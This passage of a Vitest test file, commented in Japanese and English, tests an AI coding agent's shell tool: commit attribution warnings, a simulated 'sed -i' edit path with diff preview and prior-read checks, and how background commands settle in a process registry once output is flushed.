          const respond =
            joined === 'rev-parse HEAD'
              ? `${postSha}\n`
              : joined.startsWith('rev-list --count')
                ? '1\n'
                : null;
          queueMicrotask(() =>
            respond === null
              ? callback(new Error(`unexpected git call: ${joined}`), '', '')
              : callback(null, respond, ''),
          );
          return { on: vi.fn() };
        },
      );
      //
      // 日本語
      // 差分解析はモックしたサービスを通る: コミット自体は遅延させた結果を受け取り、runGit の調査は
      // サブコマンドごとに用意した出力を受け取る。
      // The diff analysis goes through the mocked service: the commit gets
      // the deferred result, runGit probes get canned per-subcommand output.
      const probes: Array<[flag: string, output: string]> = [
        ['rev-parse --verify', `${preSha}\n`],
        ['log -1 --pretty=%P', `${preSha}\n`],
        ['rev-parse --show-toplevel', '/test/dir\n'],
        ['--name-only', 'file.txt\n'],
        ['--name-status', 'M\tfile.txt\n'],
        ['--numstat', '1\t0\tfile.txt\n'],
      ];
      mockShellExecutionService.mockImplementation((cmd: string) => {
        if (cmd.startsWith('git commit')) {
          return {
            pid: 12345,
            result: new Promise<ShellExecutionResult>((resolve) => {
              resolveExecutionPromise = resolve;
            }),
          };
        }
        const probeOutput =
          probes.find(([flag]) => cmd.includes(flag))?.[1] ?? '';
        return {
          pid: 12345,
          result: Promise.resolve(shellResult({ output: probeOutput })),
        };
      });
      //
      // 日本語
      // コミットに AI が触ったファイルが 1 つあるよう帰属シングルトンをスタブ化し（crypto をモックしているので
      // 本物の recordEdit のハッシュ計算は壊れる）、ノートのペイロード構築で例外を投げて catch 分岐で警告させる。
      // Stub the attribution singleton so the commit has one AI-touched file
      // (the mocked `crypto` breaks the real recordEdit's hashing), then make
      // the note payload build throw so the catch branch warns.
      const attributionService = CommitAttributionService.getInstance();
      vi.spyOn(attributionService, 'hasAttributions').mockReturnValue(true);
      vi.spyOn(attributionService, 'matchCommittedFiles').mockReturnValue(
        new Set(['/test/dir/file.txt']),
      );
      vi.spyOn(attributionService, 'generateNotePayload').mockImplementation(
        () => {
          throw new Error(message);
        },
      );

      const promise = build('git commit -m "x"').execute(mockAbortSignal);
      await vi.waitFor(() =>
        expect(mockShellExecutionService).toHaveBeenCalled(),
      );
      return settle(promise, { output });
    };

    /** `[title, command, expected]` table rows from a `{ title: command }` map. （`{ タイトル: コマンド }` のマップから `[title, command, expected]` 形式の表の行を作る。） */
    const rowsOf = <T>(expected: T, rows: Record<string, string>) =>
      Object.entries(rows).map(([title, command]): [string, string, T] => [
        title,
        command,
        expected,
      ]);

    /** Overrides the co-author config (commit and PR attribution on). （Co-author 設定を上書きする（コミット・PR の帰属は有効）。） */
    const setCoAuthor = (name: string, email = 'bot@example.com') =>
      (mockConfig.getGitCoAuthor as Mock).mockReturnValue({
        commit: true,
        pr: true,
        name,
        email,
      });

    // 【補足】is_background: true で起動するヘルパー。バックグラウンド実行は即座にツール結果（bg_ID など）を返す。
    const runBg = (command: string) =>
      build(command, { is_background: true }).execute(mockAbortSignal);

    /** Starts `command` in the background, exits it with `result`, and returns its registry entry. （`command` をバックグラウンドで開始し、`result` で終了させ、レジストリのエントリを返す。） */
    const runBgToExit = async (
      command: string,
      result: Partial<ShellExecutionResult> = {},
    ) => {
      await runBg(command);
      const entry = registeredEntry();
      resolveExecutionPromise(shellResult(result));
      // 日本語: resultPromise に付けた .then() のマイクロタスクを流しきる。
      // Flush the .then() microtask attached to resultPromise.
      await new Promise((r) => setImmediate(r));
      return entry;
    };

    /** Runs `command` in the foreground and settles it as promoted to the background. （`command` をフォアグラウンドで実行し、バックグラウンドへ昇格した結果として決着させる。） */
    const runPromoted = (command: string, pid: number, output = '') => {
      const promise = build(command).execute(mockAbortSignal);
      resolveShellExecution({ output, exitCode: null, promoted: true, pid });
      return promise;
    };

    /** Stubs process.kill (as `true`) until this test finishes. （このテストが終わるまで process.kill を（`true` を返す）スタブにする。） */
    const spyKill = () => {
      const spy = vi.spyOn(process, 'kill').mockImplementation(() => true);
      onTestFinished(() => {
        spy.mockRestore();
      });
      return spy;
    };

    //
    // 日本語
    // 次に開かれる書き込みストリームを設定する。`finish` は待たれた時点ですぐ発火する
    // （PR-2.5 の決着処理は状態遷移の前にこれを待つため）。
    // Installs a write stream for the next open; `finish` fires as soon as
    // awaited (the PR-2.5 settle path waits on it before transitioning).
    const installWriteStream = (overrides: Record<string, Mock> = {}) => {
      const stream = {
        write: vi.fn(),
        end: vi.fn(),
        on: vi.fn(),
        once: vi.fn((event: string, handler: () => void) => {
          if (event === 'finish') handler();
        }),
        ...overrides,
      };
      vi.mocked(fs.createWriteStream).mockReturnValueOnce(
        stream as unknown as fs.WriteStream,
      );
      return stream;
    };

    /** The onSettle hook the foreground run handed to the service. （フォアグラウンド実行がサービスに渡した onSettle フック。） */
    const spawnedOnSettle = () =>
      (
        mockShellExecutionService.mock.calls[0][6] as {
          postPromote: Required<PostPromote>;
        }
      ).postPromote.onSettle;

    //
    // 日本語
    // 次の spawn を「昇格済み」として resolve させる。その前に昇格後フックを `onSpawn` に渡す。
    // 戻り値はそのフックを取得するゲッター関数。
    // Makes the next spawn resolve as promoted, first handing its post-promote
    // hooks to `onSpawn`; returns a getter for those hooks.
    const mockPromotedSpawn = (
      pid: number,
      output: string,
      onSpawn: (postPromote: PostPromote | undefined) => void = () => {},
    ) => {
      let captured: PostPromote | undefined;
      mockShellExecutionService.mockImplementationOnce((...args: unknown[]) => {
        captured = (args[6] as { postPromote?: PostPromote } | undefined)
          ?.postPromote;
        onSpawn(captured);
        return {
          pid,
          result: Promise.resolve(
            shellResult({ output, exitCode: null, promoted: true, pid }),
          ),
        };
      });
      return () => captured;
    };

    // 【補足】出力キャプチャの上限を超えて一部が捨てられた場合、元の出力サイズは不明（null）と申告し、
    // truncatedByProducer（出力元で切り詰め済み）を true にすることを確認。
    it('declares the raw size unknown when the capture bound discarded output', async () => {
      const output = 'o'.repeat(5_000);
      const clipped = await runFg('yes', {
        output,
        outputCaptureLimitExceeded: true,
      });
      expect(clipped.rawOutputSize).toBeNull();
      expect(clipped.truncatedByProducer).toBe(true);

      //
      // 日本語
      // 対照実験: 破棄がない同じ本文はサイズが測られる。したがって上の null はキャプチャ上限によるもので、
      // 「シェルが常に申告しない」わけではない。
      // Control: the same body without a discard is still measured, so the
      // null above is the capture bound and not "shell never declares".
      const whole = await runFg('yes', { output });
      expect(whole.rawOutputSize).not.toBeNull();
      expect(whole.truncatedByProducer).toBeUndefined();
    });

    // 【補足】`sed -i` による置換を、実際のコマンド実行ではなくツール内部でファイル編集として「模擬」する機能のテスト。
    // 編集前に差分プレビューを出してユーザー確認を取り（confirmation type 'edit'）、FileSystemService 経由で書き込む。
    // 書き込み前に「そのファイルを事前に読んだか」（FileReadCache）を確認するなど、Edit ツールと同じ安全策を適用する。
    describe('simulated sed edit', () => {
      const expectedSedFilePath = path.resolve('/test/dir', 'file.txt');
      const SED = "sed -i 's/foo/bar/' file.txt";
      const buildSed = (command = SED, params: Partial<ShellToolParams> = {}) =>
        build(command, { directory: '/test/dir', ...params });
      const sedMeta = () => ({
        bom: false,
        encoding: 'utf-8',
        lineEnding: 'lf',
      });
      /** A readTextFile result for the sed target. （sed 対象ファイルの readTextFile の結果。） */
      const sedFile = (content = 'foo\n') => ({ content, _meta: sedMeta() });
      /** The writeTextFile call a simulated sed edit makes. （模擬 sed 編集が行う writeTextFile 呼び出しの引数。） */
      const sedWrite = (content: string) => ({
        path: expectedSedFilePath,
        content,
        toolWriteOrigin: 'shell_sed_edit',
        _meta: sedMeta(),
      });

      /** The confirmation details, asserted to be an edit preview. （確認ダイアログの詳細を取得し、それが編集プレビュー（edit）であることを検証する。） */
      const editDetails = async (
        invocation: ToolInvocation<ShellToolParams, ToolResult>,
        signal = mockAbortSignal,
      ) => {
        const details = await invocation.getConfirmationDetails(signal);
        expect(details.type).toBe('edit');
        // 【補足】この if は型ガード（type guard）: details.type が 'edit' だと絞り込まれ、以降で edit 専用のプロパティを型安全に読める。
        if (details.type !== 'edit') {
          throw new Error('expected edit confirmation');
        }
        return details;
      };

      // 【補足】ユーザーが「一度だけ許可（ProceedOnce）」を選んだ状態を再現するヘルパー。
      const confirmSedEdit = async (
        invocation: ToolInvocation<ShellToolParams, ToolResult>,
        signal = mockAbortSignal,
      ) =>
        (await editDetails(invocation, signal)).onConfirm(
          ToolConfirmationOutcome.ProceedOnce,
        );

      /** Answers the confirmation with `outcome` (no preview-type check). （確認に `outcome` で応答する（プレビュー種別のチェックはしない）。） */
      const confirmWith = async (
        invocation: ToolInvocation<ShellToolParams, ToolResult>,
        outcome = ToolConfirmationOutcome.ProceedOnce,
        payload?: { newContent: string },
      ) =>
        (await invocation.getConfirmationDetails(mockAbortSignal)).onConfirm(
          outcome,
          payload,
        );

      /** Asserts no shell spawned and no backup or write happened. （シェルが起動されず、バックアップも書き込みも行われていないことを検証する。） */
      const expectSedSkipped = () =>
        expectNotCalled(
          mockShellExecutionService,
          mockFileHistoryService.trackEdit,
          mockFileSystemService.writeTextFile,
        );

      /** Builds a sed invocation, accepts its edit preview, and executes it. （sed の invocation を作り、編集プレビューを承認して実行する。） */
      const applySed = async (command = SED) => {
        const invocation = buildSed(command);
        await confirmSedEdit(invocation);
        return invocation.execute(mockAbortSignal);
      };

      /** Previews `command`, starts executing it, and asserts a raw exec preview. （`command` のプレビューを取得して実行を開始し、生コマンドの実行（exec）プレビューであることを検証する。） */
      const previewExec = async (command = SED) => {
        const invocation = buildSed(command);
        const details =
          await invocation.getConfirmationDetails(mockAbortSignal);
        const resultPromise = invocation.execute(mockAbortSignal);
        expect(details.type).toBe('exec');
        return { details, resultPromise };
      };

      /** Settles a shell fallback with 'done' and asserts the model sees it. （シェル実行へのフォールバックを 'done' で決着させ、モデルにその出力が見えることを検証する。） */
      const expectShellDone = async (resultPromise: Promise<ToolResult>) => {
        resolveShellExecution({ output: 'done' });
        expect((await resultPromise).llmContent).toContain(
          'Output (stdout and stderr combined): done',
        );
      };

      // 【補足】条件を満たす sed -i は、差分（-foo / +bar）付きの編集確認として表示されることを確認。
      it('renders a qualifying sed -i command as an edit confirmation', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const details = await editDetails(buildSed());

        expect(details.filePath).toBe(expectedSedFilePath);
        expect(details.originalContent).toBe('foo\n');
        expect(details.newContent).toBe('bar\n');
        expect(details.hideModify).toBe(true);
        expect(details.fileDiff).toContain('-foo');
        expect(details.fileDiff).toContain('+bar');
      });

      // 【補足】事前にプレビュー（getConfirmationDetails）が作られていない場合は、模擬せず通常のシェル実行になることを確認。
      it('falls back to shell execution when sed has no prepared preview', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(
          sedFile('foo foo\n'),
        );

        const resultPromise = buildSed("sed -i 's/foo/bar/g' file.txt").execute(
          mockAbortSignal,
        );

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockFileHistoryService.trackEdit).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        await vi.waitFor(() =>
          expect(mockShellExecutionService).toHaveBeenCalled(),
        );

        await expectShellDone(resultPromise);
      });

      // 【補足】プレビュー承認後は、シェルを起動せずツール内部でファイルを書き換えることを確認。
      // trackEdit（ファイル履歴のバックアップ、巻き戻し用）→ writeTextFile の順で処理される。
      it('applies a qualifying sed -i command without spawning a shell after preview', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(
          sedFile('foo foo\n'),
        );

        const result = await applySed("sed -i 's/foo/bar/g' file.txt");

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockDebugLogger.debug).toHaveBeenCalledWith(
          'executing simulated sed edit',
          { command: "sed -i 's/foo/bar/g' file.txt" },
        );
        expect(mockFileHistoryService.trackEdit).toHaveBeenCalledWith(
          expectedSedFilePath,
        );
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          sedWrite('bar bar\n'),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      // 【補足】置換対象が見つからず内容が変わらない場合は書き込まないことを確認。
      it('does not write when a simulated sed edit makes no changes', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const result = await applySed("sed -i 's/bar/baz/' file.txt");

        expectSedSkipped();
        expect(result.llmContent).toContain('sed edit made no changes');
      });

      it('does not report a CRLF edit whose only effect is the carriage return', async () => {
        //
        // 日本語
        // dotAll モードでは `.$` が `\r` を消費するが、書き込み時に CRLF が復元されるので、
        // ディスク上のバイト列は元と同一になる。
        // 【補足】改行コードが CRLF（Windows 形式）のファイルを想定したテスト。
        // `.$` consumes the `\r` under dotAll, but the write path restores CRLF,
        // so the bytes on disk would be identical to the original.
        mockFileSystemService.readTextFile.mockResolvedValue({
          content: 'abc\r\n',
          _meta: { ...sedMeta(), lineEnding: 'crlf' },
        });

        const result = await applySed("sed -i 's/.$//' file.txt");

        expectSedSkipped();
        expect(result.llmContent).toContain('sed edit made no changes');
      });

      it('still skips that CRLF edit when the file carries a BOM', async () => {
        //
        // 日本語
        // 読み込み結果は BOM を除いた内容を返すので、予測は内容の文字列同士で比較する必要がある。
        // そうしないと BOM のバイト分で不一致になる。
        // The read returns the content without the BOM, so the prediction has
        // to compare content strings or the BOM bytes make it unequal.
        mockFileSystemService.readTextFile.mockResolvedValue({
          content: 'abc\r\n',
          _meta: { ...sedMeta(), bom: true, lineEnding: 'crlf' },
        });

        const result = await applySed("sed -i 's/.$//' file.txt");

        expectSedSkipped();
        expect(result.llmContent).toContain('sed edit made no changes');
      });

      it('writes a CRLF edit whose bytes do change', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue({
          content: 'foo\r\n',
          _meta: { ...sedMeta(), lineEnding: 'crlf' },
        });

        const result = await applySed("sed -i 's/foo/bar/' file.txt");

        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          expect.objectContaining({ content: 'bar\r\n' }),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      // 【補足】実行時の再読み込みエラー（ENOENT=ファイルなし、EACCES=権限なし）を ToolErrorType に対応付けることを確認。
      // $code はテーブルの各行オブジェクトの code プロパティがタイトルに埋め込まれる記法。
      it.each([
        { code: 'ENOENT', type: ToolErrorType.FILE_NOT_FOUND },
        { code: 'EACCES', type: ToolErrorType.READ_CONTENT_FAILURE },
      ])('maps sed execute read error $code', async ({ code, type }) => {
        mockFileSystemService.readTextFile
          .mockResolvedValueOnce(sedFile())
          .mockRejectedValueOnce(Object.assign(new Error(code), { code }));

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        expect(result.error?.type).toBe(type);
      });

      // 【補足】書き込みエラー（権限なし・容量不足・ディレクトリ）を適切なエラー種別に変換し、
      // 「バックアップ記録後に書き込み失敗した」旨を警告ログに出すことを確認。
      it.each([
        { code: 'EACCES', type: ToolErrorType.PERMISSION_DENIED },
        { code: 'ENOSPC', type: ToolErrorType.NO_SPACE_LEFT },
        { code: 'EISDIR', type: ToolErrorType.TARGET_IS_DIRECTORY },
      ])('maps sed write error $code', async ({ code, type }) => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        mockFileSystemService.writeTextFile.mockRejectedValue(
          Object.assign(new Error(code), { code }),
        );

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(result.error?.type).toBe(type);
        expect(mockDebugLogger.warn).toHaveBeenCalledWith(
          expect.stringContaining(
            'sed edit write failed after file history backup was recorded',
          ),
        );
      });

      // 【補足】ファイル履歴のバックアップに失敗しても、編集自体は続行する（致命的ではない）ことを確認。
      it('continues applying a simulated sed edit when file history tracking fails', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        mockFileHistoryService.trackEdit.mockRejectedValue(
          new Error('backup failed'),
        );

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockDebugLogger.warn).toHaveBeenCalledWith(
          expect.stringContaining('file history trackEdit failed for sed edit'),
        );
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          sedWrite('bar\n'),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      // 【補足】コミット帰属の記録や読み込みキャッシュ更新の失敗も致命的ではなく、警告ログだけで続行することを確認。
      it('logs non-fatal sed attribution and read-cache failures', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        vi.spyOn(
          CommitAttributionService.getInstance(),
          'recordEdit',
        ).mockImplementation(() => {
          throw new Error('attribution failed');
        });
        vi.mocked(fs.statSync).mockReturnValue({} as fs.Stats);
        mockFileReadCache.recordWrite.mockImplementation(() => {
          throw new Error('cache failed');
        });

        const result = await applySed();

        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalled();
        for (const warning of [
          'commit attribution recordEdit failed for sed edit',
          'file read cache recordWrite failed for sed edit',
        ]) {
          expect(mockDebugLogger.warn).toHaveBeenCalledWith(
            expect.stringContaining(warning),
          );
        }
        expect(result.llmContent).toContain('sed edit applied');
      });

      // 【補足】ユーザーが確認ダイアログで内容を手直し（inline modification）した場合、その内容で書き込むことを確認。
      // ユーザーが書いた内容なので AI の編集として帰属記録（recordEdit）はしない。
      it('applies confirmed inline modifications to a simulated sed edit', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        const recordEditSpy = vi.spyOn(
          CommitAttributionService.getInstance(),
          'recordEdit',
        );

        const invocation = buildSed();
        await confirmWith(invocation, ToolConfirmationOutcome.ProceedOnce, {
          newContent: 'baz\n',
        });
        const result = await invocation.execute(mockAbortSignal);

        expectNotCalled(mockShellExecutionService, recordEditSpy);
        expect(mockFileSystemService.writeTextFile).toHaveBeenCalledWith(
          sedWrite('baz\n'),
        );
        expect(result.llmContent).toContain('sed edit applied');
      });

      // 【補足】実行時の再読み込み後に中断（abort）された場合は書き込まないことを確認。
      it('does not write when sed execution is cancelled after reading', async () => {
        const abortController = new AbortController();
        mockFileSystemService.readTextFile
          .mockResolvedValueOnce(sedFile())
          .mockImplementationOnce(async () => {
            abortController.abort();
            return sedFile();
          });

        const invocation = buildSed();
        await confirmSedEdit(invocation, abortController.signal);
        const result = await invocation.execute(abortController.signal);

        expectSedSkipped();
        expect(result.llmContent).toContain('Command was cancelled');
      });

      // 【補足】書き込み中に中断が始まっても、書き込みの完了を待ってから結果を返すことを確認
      // （途中で返すと、ファイルが書き換わったのに「キャンセルされた」と報告する不整合が起きる）。
      it('awaits an in-flight sed write after cancellation starts', async () => {
        const abortController = new AbortController();
        let resolveWrite!: () => void;
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());
        mockFileSystemService.writeTextFile.mockReturnValue(
          new Promise((resolve) => {
            resolveWrite = () => resolve({});
          }),
        );

        const invocation = buildSed();
        await confirmSedEdit(invocation);

        const resultPromise = invocation.execute(abortController.signal);
        await vi.waitFor(() =>
          expect(mockFileSystemService.writeTextFile).toHaveBeenCalled(),
        );

        let settled = false;
        void resultPromise.then(() => {
          settled = true;
        });
        abortController.abort();
        await Promise.resolve();

        expect(settled).toBe(false);

        resolveWrite();
        const result = await resultPromise;

        expect(result.llmContent).toContain('sed edit applied');
      });

      // 【補足】事前にファイルを読んでいない（キャッシュ状態 'unknown'）場合は編集を拒否することを確認。
      // LLM がファイル内容を知らずに書き換える事故を防ぐための、Edit ツールと共通の安全策。
      it('rejects simulated sed edits when the file was not read first', async () => {
        mockFileReadCache.check.mockReturnValue({ state: 'unknown' });
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const invocation = buildSed();

        await expect(
          invocation.getConfirmationDetails(mockAbortSignal),
        ).rejects.toMatchObject({
          errorType: ToolErrorType.EDIT_REQUIRES_PRIOR_READ,
        });
        const result = await invocation.execute(mockAbortSignal);

        expect(result.error?.type).toBe(ToolErrorType.EDIT_REQUIRES_PRIOR_READ);
        expect(mockShellExecutionService).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      });

      // 【補足】準備済みの sed 編集が、実行開始前にタイムアウト済みだった場合のメッセージとエラー種別を確認。
      it('reports timeout when a prepared sed edit times out before execution', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        const invocation = buildSed(SED, { timeout: 5000 });
        await confirmSedEdit(invocation);

        stubAbortSignal(fakeSignal(true, { name: 'TimeoutError' }));
        const result = await invocation.execute(mockAbortSignal);

        expectSedSkipped();
        const message =
          'Command timed out after 5000ms before it could complete.';
        const text = `${message} There was no output before it timed out.`;
        expect(result.llmContent).toBe(text);
        expect(shellResultText(result.returnDisplay)).toBe(text);
        expect(result.error).toEqual({
          message,
          type: ToolErrorType.EXECUTION_TIMEOUT,
        });
      });

      // 【補足】「常に許可（ProceedAlways）」を選ぶと承認モードが AUTO_EDIT（編集の自動承認）に切り替わることを確認。
      it('switches approval mode when sed edit confirmation proceeds always', async () => {
        mockFileSystemService.readTextFile.mockResolvedValue(sedFile());

        await confirmWith(buildSed(), ToolConfirmationOutcome.ProceedAlways);

        expect(mockConfig.setApprovalMode).toHaveBeenCalledWith(
          ApprovalMode.AUTO_EDIT,
        );
      });

      // 【補足】バックアップ接尾辞付き（-i.bak）や bash -c で包まれた sed など、模擬できない形は通常のシェル実行にフォールバックすることを確認。
      it.each([
        [
          'falls back to shell execution for sed backup suffixes',
          "sed -i.bak 's/foo/bar/' file.txt",
        ],
        [
          'falls back to shell execution for env-prefixed shell wrappers',
          'LC_ALL=C bash -c "sed -i \'s/foo/bar/\' file.txt"',
        ],
        [
          'falls back to shell execution for env-prefixed unwrapped sed commands',
          `bash -c "LC_ALL=C sed -i 's/foo/bar/' file.txt"`,
        ],
      ])('%s', async (_title, command) => {
        const { resultPromise } = await previewExec(command);

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockShellExecutionService).toHaveBeenCalled();

        await expectShellDone(resultPromise);
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      });

      // 【補足】バックグラウンド指定の sed は模擬せずバックグラウンドで実行することを確認。
      it('falls back to shell execution for background sed commands', async () => {
        const result = await buildSed(SED, { is_background: true }).execute(
          mockAbortSignal,
        );

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        expectSpawned("sed -i 's/foo/bar/' file.txt", {
          cwd: '/test/dir',
          background: true,
        });
        expectText(result.llmContent, ['Background shell started.', 'id: bg_']);
      });

      // 【補足】プレビュー時にファイルを読めない（テキストでない等）場合は、警告付きで生コマンドの確認に切り替えることを確認。
      it('falls back to shell execution when sed preview cannot read the file', async () => {
        mockFileSystemService.readTextFile.mockRejectedValue(
          new Error('not text'),
        );

        const { details, resultPromise } = await previewExec();

        if (details.type !== 'exec') {
          throw new Error('expected exec confirmation');
        }
        expect(details.warnings).toContain(
          'Sed edit preview unavailable; showing raw shell command confirmation.',
        );
        expect(mockFileSystemService.readTextFile).toHaveBeenCalledTimes(1);
        expect(mockShellExecutionService).toHaveBeenCalled();

        await expectShellDone(resultPromise);
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
      });

      // 【補足】対象がシンボリックリンクの場合は（リンク先の誤編集を避けるため）模擬せずシェル実行することを確認。
      it('falls back to shell execution when the sed target is a symlink', async () => {
        vi.mocked(fs.lstatSync).mockReturnValue({
          isSymbolicLink: () => true,
        } as fs.Stats);

        const { resultPromise } = await previewExec();

        expect(mockFileSystemService.readTextFile).not.toHaveBeenCalled();
        expect(mockFileSystemService.writeTextFile).not.toHaveBeenCalled();
        expect(mockShellExecutionService).toHaveBeenCalled();

        await expectShellDone(resultPromise);
      });

      // 【補足】確認後〜実行までの間にファイルが変更された場合は書き込みを拒否することを確認（他者の変更の上書き防止）。
      it('rejects when the file changed after the sed edit confirmation', async () => {
        mockFileSystemService.readTextFile
          .mockResolvedValueOnce(sedFile())
          .mockResolvedValueOnce(sedFile('baz\n'));

        const invocation = buildSed();
        await confirmWith(invocation);
        const result = await invocation.execute(mockAbortSignal);

        expectSedSkipped();
        expect(result.error?.type).toBe(ToolErrorType.FILE_CHANGED_SINCE_READ);
      });
    });

    // 【補足】ここから: バックグラウンド実行（is_background: true）のテスト。
    // バックグラウンドのプロセスはレジストリ（BackgroundShellRegistry）で管理され、出力はファイルに書き出される。
    it('runs background commands as managed pool entries (no & / pgrep wrap)', async () => {
      const result = await runBg('npm start');

      //
      // 日本語
      // '&' も pgrep の包みもなしにそのまま spawn し、ストリーミング有効にすることで、開発サーバーや
      // ファイル監視（watcher）の出力が届いた順に出力ファイルへ書き込まれる。
      // Spawned unwrapped (no '&', no pgrep envelope), streaming so dev-server
      // / watcher output reaches the output file as it arrives.
      expectSpawned('npm start', { cwd: '/test/dir', background: true });
      expect(registry.register).toHaveBeenCalledTimes(1);
      const entry = registeredEntry();
      expect(entry.command).toBe('npm start');
      expect(entry.cwd).toBe('/test/dir');
      expect(entry.status).toBe('running');
      expect(entry.pid).toBe(12345);
      expect(typeof entry.shellId).toBe('string');
      expect(entry.outputPath).toContain('shell-');
      // 日本語: ID と出力パスを返してすぐ戻る。会話のターンはブロックされない。
      // Returns immediately with id + output path; the turn isn't blocked.
      expectText(result.llmContent, [entry.shellId, entry.outputPath]);
    });

    // 【補足】プロセスが正常終了（exit 0）したらレジストリの complete が呼ばれることを確認。
    it('settles a background entry as completed when the process exits cleanly', async () => {
      const entry = await runBgToExit('true');

      expect(registry.complete).toHaveBeenCalledWith(
        entry.shellId,
        0,
        expect.any(Number),
      );
      expectNotCalled(registry.fail, registry.cancel);
    });

    // 【補足】spawn 失敗などのエラーなら fail が呼ばれることを確認。
    it('settles a background entry as failed when ShellExecutionService reports error', async () => {
      const entry = await runBgToExit('no-such-command', {
        exitCode: null,
        error: new Error('spawn ENOENT'),
      });

      expect(registry.fail).toHaveBeenCalledWith(
        entry.shellId,
        'spawn ENOENT',
        expect.any(Number),
      );
      expect(registry.complete).not.toHaveBeenCalled();
    });

    it('settles a background entry as failed on non-zero exit code (no error object)', async () => {
      //
      // 日本語
      // エラーもシグナルもない非 0 終了は、かつて `completed` に分類されており、失敗した `npm test` や `false` を
      // 成功として誤報告していた。
      // A clean non-zero exit (no error, no signal) was once bucketed as
      // `completed`, misreporting a failed `npm test` / `false` as success.
      const entry = await runBgToExit('false', { exitCode: 1 });

      expect(registry.fail).toHaveBeenCalledWith(
        entry.shellId,
        expect.stringContaining('exited with code 1'),
        expect.any(Number),
      );
      expect(registry.complete).not.toHaveBeenCalled();
    });

    // 【補足】出力ファイルへの書き込みが完了（'finish'）する前に「終了」状態にしてはいけないことを検証する群。
    describe('background settle waits for the output stream flush', () => {
      //
      // 日本語
      // `stream.end()` は非同期: 'finish' 前に状態を遷移させると、利用者（とステータス sidecar）に終了状態が見えているのに
      // 末尾の出力がまだディスクにない状態になる。ここのストリームは、テストが指示したときだけイベントを発火する。
      // `stream.end()` is async: transitioning before 'finish' shows consumers
      // (and the status sidecar) a terminal status while trailing output is
      // not yet on disk. These streams fire events only when the test says so.
      // 【補足】テスト側が emit() を呼んだときだけ 'finish' / 'error' を発火する「遅延ストリーム」を作る。
      // once で登録されたハンドラを Map に溜めておき、emit で取り出して実行（一度きり）する。
      const makeDeferredStream = () => {
        const handlers = new Map<string, Array<() => void>>();
        return {
          write: vi.fn(),
          end: vi.fn(),
          on: vi.fn(),
          once: vi.fn((event: string, handler: () => void) => {
            const list = handlers.get(event) ?? [];
            list.push(handler);
            handlers.set(event, list);
          }),
          emit: (event: string) => {
            const list = handlers.get(event) ?? [];
            handlers.set(event, []);
            for (const h of list) h();
          },
        };
      };

      // 【補足】遅延ストリームを使ってバックグラウンド実行を開始・終了させ、flush（end()）が要求されたことを確認する。
      const startBackgroundAndExit = async (
        deferred: { end: Mock },
        { expectFlushRequested = true } = {},
      ): Promise<{ shellId: string }> => {
        vi.mocked(fs.createWriteStream).mockReturnValueOnce(
          deferred as unknown as fs.WriteStream,
        );
        const entry = await runBgToExit('true');
        if (expectFlushRequested) {
          // The stream has been asked to flush…
          // 日本語: ストリームには flush が要求されている…
          expect(deferred.end).toHaveBeenCalledTimes(1);
        }
        return { shellId: entry.shellId };
      };

      const expectCompletedOnce = (shellId: string) => {
        expect(registry.complete).toHaveBeenCalledTimes(1);
        expect(registry.complete).toHaveBeenCalledWith(
          shellId,
          0,
          expect.any(Number),
        );
      };

      // 【補足】'finish' が来るまで complete を呼ばず、来たら 1 回だけ呼ぶことを確認。
      it('holds the registry transition until the stream finish event', async () => {
        const deferred = makeDeferredStream();
        const { shellId } = await startBackgroundAndExit(deferred);

        // …but the registry must NOT transition before the flush completes:
        // this is the truncated-log window.
        // 日本語: …しかし flush 完了前にレジストリを遷移させてはならない。ここがログが途中で切れる時間帯。
        expect(registry.complete).not.toHaveBeenCalled();

        deferred.emit('finish');
        expectCompletedOnce(shellId);

        // The still-armed 'error' listener firing later must not re-transition.
        // (A second 'finish' would be vacuous: `once` drained its handler.)
        //
        // 日本語
        // まだ登録されている 'error' リスナーが後から発火しても、再遷移してはならない。
        // （2 回目の 'finish' を試しても無意味: `once` がハンドラを消費済みのため。）
        deferred.emit('error');
        expect(registry.complete).toHaveBeenCalledTimes(1);
      });

      it('still transitions when the stream errors instead of finishing', async () => {
        //
        // 日本語
        // 死んだストリーム（`.end()` と競合する EIO / ENOSPC）でエントリを running のまま放置してはならない。
        // flush はベストエフォート、状態遷移は必須。
        // A dead stream (EIO / ENOSPC racing `.end()`) must not strand the
        // entry as running: the flush is best-effort, the transition mandatory.
        const deferred = makeDeferredStream();
        const { shellId } = await startBackgroundAndExit(deferred);
        expect(registry.complete).not.toHaveBeenCalled();

        deferred.emit('error');
